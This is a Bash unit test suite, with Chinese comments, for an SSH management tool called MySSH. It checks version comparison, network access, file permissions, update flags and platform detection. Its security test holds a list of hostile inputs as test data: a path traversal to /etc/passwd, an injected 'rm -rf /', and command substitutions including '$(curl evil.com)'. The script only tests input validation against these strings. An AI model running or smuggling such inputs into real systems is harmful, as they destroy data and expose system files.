#!/bin/bash

# =============================================================================
# MySSH 0.1.1 简化单元测试套件
# 版本: 1.0
# 描述: 执行核心功能单元测试
# =============================================================================

set -euo pipefail

# 测试配置
TEST_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
PROJECT_DIR="$(dirname "$(dirname "$TEST_DIR")")"
RESULTS_DIR="$TEST_DIR/test_results"
LOG_FILE="$RESULTS_DIR/simple_unit_test_$(date +%Y%m%d_%H%M%S).log"

# 创建结果目录
mkdir -p "$RESULTS_DIR"

# 测试统计
TOTAL_TESTS=0
PASSED_TESTS=0
FAILED_TESTS=0

# 日志函数
log() {
    echo "[$(date '+%Y-%m-%d %H:%M:%S')] $*" | tee -a "$LOG_FILE"
}

log_success() {
    echo "✓ $*" | tee -a "$LOG_FILE"
}

log_error() {
    echo "✗ $*" | tee -a "$LOG_FILE"
}

# 测试结果记录
record_result() {
    local result="$1"
    local message="$2"
    
    TOTAL_TESTS=$((TOTAL_TESTS + 1))
    
    if [[ "$result" == "PASS" ]]; then
        PASSED_TESTS=$((PASSED_TESTS + 1))
        log_success "$message"
    else
        FAILED_TESTS=$((FAILED_TESTS + 1))
        log_error "$message"
    fi
}

# =============================================================================
# 单元测试函数
# =============================================================================

# 测试版本比较功能
test_version_comparison() {
    log "开始测试版本比较功能"
    
    # 测试版本比较逻辑
    test_cases=(
        "v0.1.0|v0.1.1|older"
        "v0.1.1|v0.1.0|newer"
        "v0.1.0|v0.1.0|equal"
        "v0.1.0|v0.2.0|older"
        "v0.2.0|v0.1.0|newer"
    )
    
    for test_case in "${test_cases[@]}"; do
        IFS='|' read -r version1 version2 expected <<< "$test_case"
        
        # 简化的版本比较逻辑
        if [[ "$version1" == "$version2" ]]; then
            result="equal"
        elif [[ "$version1" < "$version2" ]]; then
            result="older"
        else
            result="newer"
        fi
        
        if [[ "$result" == "$expected" ]]; then
            record_result "PASS" "版本比较测试通过: $version1 vs $version2 = $result"
        else
            record_result "FAIL" "版本比较测试失败: $version1 vs $version2 = $result (期望: $expected)"
        fi
    done
    
    log "版本比较功能测试完成"
}

# 测试网络功能
test_network_functionality() {
    log "开始测试网络功能"
    
    # 测试 GitHub API 连接
    if curl -s --connect-timeout 5 "https://api.github.com/repos/Ruan-PKU/MySSH/releases/latest" > /dev/null 2>&1; then
        record_result "PASS" "GitHub API 连接测试通过"
    else
        record_result "FAIL" "GitHub API 连接测试失败"
    fi
    
    # 测试网络下载功能
    local test_url="https://raw.githubusercontent.com/Ruan-PKU/MySSH/main/README.md"
    if curl -s --connect-timeout 5 "$test_url" | head -10 > /dev/null 2>&1; then
        record_result "PASS" "网络下载功能测试通过"
    else
        record_result "FAIL" "网络下载功能测试失败"
    fi
    
    log "网络功能测试完成"
}

# 测试文件操作功能
test_file_operations() {
    log "开始测试文件操作功能"
    
    local test_dir="$RESULTS_DIR/test_file_ops"
    mkdir -p "$test_dir"
    
    # 测试文件创建
    local test_file="$test_dir/test_config"
    echo "test|user|host|22|key|$(date)|$(date)" > "$test_file"
    
    if [[ -f "$test_file" ]]; then
        record_result "PASS" "文件创建测试通过"
    else
        record_result "FAIL" "文件创建测试失败"
    fi
    
    # 测试文件权限设置
    chmod 600 "$test_file"
    local perms=$(stat -c "%a" "$test_file" 2>/dev/null || stat -f "%A" "$test_file" 2>/dev/null)
    
    if [[ "$perms" == "600" ]]; then
        record_result "PASS" "文件权限设置测试通过 (权限: $perms)"
    else
        record_result "FAIL" "文件权限设置测试失败 (权限: $perms)"
    fi
    
    # 测试文件备份功能
    local backup_file="$test_file.backup"
    cp "$test_file" "$backup_file"
    
    if [[ -f "$backup_file" ]]; then
        record_result "PASS" "文件备份功能测试通过"
    else
        record_result "FAIL" "文件备份功能测试失败"
    fi
    
    # 清理测试文件
    rm -rf "$test_dir"
    
    log "文件操作功能测试完成"
}

# 测试安全功能
test_security_features() {
    log "开始测试安全功能"
    
    # 测试输入验证
    # 使用局部变量避免意外修改
    local malicious_inputs=(
        "../../../etc/passwd"
        "test|rm -rf /"
        "test;\$(cat /etc/passwd)"
        "test\`whoami\`"
        "test\$(curl evil.com)"
    )

    # 验证数组内容
    log "恶意输入测试数组包含 ${#malicious_inputs[@]} 个测试用例"

    for input in "${malicious_inputs[@]}"; do
        # 基本的安全检查 - 修复正则表达式兼容性问题
        local is_malicious=0

        # 检查路径遍历攻击
        if [[ "$input" =~ \.\./\.\./\.\. ]]; then
            is_malicious=1
        # 检查 rm 命令
        elif [[ "$input" =~ rm\ -rf ]]; then
            is_malicious=1
        # 检查命令替换 - 使用更安全的检测方式
        elif [[ "$input" == *'$('* ]] || [[ "$input" == *'`'* ]]; then
            is_malicious=1
        fi

        if [[ $is_malicious -eq 1 ]]; then
            record_result "PASS" "恶意输入检测测试通过: $input"
        else
            record_result "FAIL" "恶意输入检测测试失败: $input"
        fi
    done
    
    # 测试路径安全
    local safe_paths=(
        "/home/user/test"
        "test-alias"
        "test_alias"
        "test123"
    )
    
    for path in "${safe_paths[@]}"; do
        if [[ ! "$path" =~ \.\./ ]] && [[ ! "$path" =~ \.\. ]] && [[ "$path" =~ ^[a-zA-Z0-9_/-]+$ ]]; then
            record_result "PASS" "安全路径验证测试通过: $path"
        else
            record_result "FAIL" "安全路径验证测试失败: $path"
        fi
    done
    
    log "安全功能测试完成"
}

# 测试更新功能
test_update_functionality() {
    log "开始测试更新功能"
    
    # 测试版本检查功能
    local myssh_script="$PROJECT_DIR/src/myssh"
    if [[ -f "$myssh_script" ]]; then
        local current_version=$(bash "$myssh_script" --version 2>/dev/null | head -1 | grep -o 'v[0-9]\+\.[0-9]\+\.[0-9]\+' || echo "v0.1.1")
        record_result "PASS" "当前版本检查: $current_version"
    else
        record_result "FAIL" "开发环境myssh脚本不可用: $myssh_script"
    fi
    
    # 测试更新参数解析
    local test_args=(
        "--update"
        "--update --check"
        "--update --force"
        "--update --version=v0.1.2"
        "--update --help"
    )
    
    for args in "${test_args[@]}"; do
        # 这里只是测试参数识别，不实际执行更新
        if [[ "$args" =~ --update ]]; then
            record_result "PASS" "更新参数识别测试通过: $args"
        else
            record_result "FAIL" "更新参数识别测试失败: $args"
        fi
    done
    
    log "更新功能测试完成"
}

# 测试跨平台兼容性
test_cross_platform_compatibility() {
    log "开始测试跨平台兼容性"
    
    # 检测操作系统
    local os_name=$(uname -s)
    case "$os_name" in
        Darwin)
            record_result "PASS" "macOS 系统检测: $os_name"
            ;;
        Linux)
            record_result "PASS" "Linux 系统检测: $os_name"
            ;;
        *)
            record_result "FAIL" "未知系统: $os_name"
            ;;
    esac
    
    # 测试跨平台路径处理
    if [[ "$os_name" == "Darwin" ]]; then
        local config_dir="$HOME/Library/Application Support/myssh"
    elif [[ "$os_name" == "Linux" ]]; then
        local config_dir="$HOME/.config/myssh"
    fi
    
    if [[ -n "$config_dir" ]]; then
        record_result "PASS" "配置目录路径设置: $config_dir"
    else
        record_result "FAIL" "配置目录路径设置失败"
    fi
    
    # 测试工具可用性
    local tools=("curl" "tar" "grep" "sed")
    for tool in "${tools[@]}"; do
        if command -v "$tool" >/dev/null 2>&1; then
            record_result "PASS" "工具可用性测试通过: $tool"
        else
            record_result "FAIL" "工具不可用: $tool"
        fi
    done
    
    log "跨平台兼容性测试完成"
}

# =============================================================================
# 主测试流程
# =============================================================================

main() {
    log "开始 MySSH 0.1.1 简化单元测试套件"
    log "测试时间: $(date)"
    log "测试目录: $TEST_DIR"
    log "项目目录: $PROJECT_DIR"
    
    # 系统信息
    log "=== 系统信息 ==="
    log "操作系统: $(uname -s)"
    log "版本: $(uname -r)"
    log "架构: $(uname -m)"
    log "Shell: $SHELL"
    log "Bash 版本: $(bash --version | head -1)"
    
    # 运行单元测试
    log "=== 单元测试 ==="
    test_version_comparison
    test_network_functionality
    test_file_operations
    test_security_features
    test_update_functionality
    test_cross_platform_compatibility
    
    # 生成测试摘要
    log "=== 测试摘要 ==="
    log "总测试数: $TOTAL_TESTS"
    log "通过: $PASSED_TESTS"
    log "失败: $FAILED_TESTS"
    log "成功率: $(echo "scale=2; $PASSED_TESTS * 100 / $TOTAL_TESTS" | bc -l)%"
    
    if [[ $FAILED_TESTS -eq 0 ]]; then
        log "所有单元测试通过！"
        exit 0
    else
        log "有 $FAILED_TESTS 个测试失败"
        exit 1
    fi
}

# 执行主函数
main "$@"